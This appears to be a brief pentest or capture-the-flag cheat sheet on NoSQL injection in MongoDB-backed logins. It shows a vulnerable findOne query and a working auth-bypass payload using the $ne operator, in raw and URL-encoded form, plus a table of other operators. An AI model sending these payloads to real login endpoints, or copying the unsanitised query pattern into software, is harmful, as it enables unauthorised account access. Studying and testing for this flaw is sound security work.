# nosql-injection-mongodb

When the backend builds a MongoDB query straight from user input without sanitising operators, you can turn a field into an operator object and bypass authentication.

The idea :
Expected query looks something like this:

```javascript
users.findOne({
  username: req.body.username,
  password: req.body.password
})
```

If the application just passes the request body in, you can make the password field an operator.

The method :
Classic auth bypass payload:

```
username=attendant&password[$ne]=x
```

URL-encoded version (handy in Burp):

```
username=attendant&password%5B%24ne%5D=x
```

Because the real password is never the string `"x"`, the condition becomes true and the document is returned.

Other operators that are useful :

| Operator   | Use              |
|------------|------------------|
| `$ne`      | Not equal        |
| `$gt`      | Greater than     |
| `$regex`   | Regex match      |
| `$exists`  | Field exists     |
| `$in`      | Value in array   |

Notes :
- This works when the framework parses `password[$ne]` into a nested object (Express body-parser does this by default in many setups).
- Always test with a username you know exists.
- Pure query manipulation — no need for JavaScript injection in most cases.
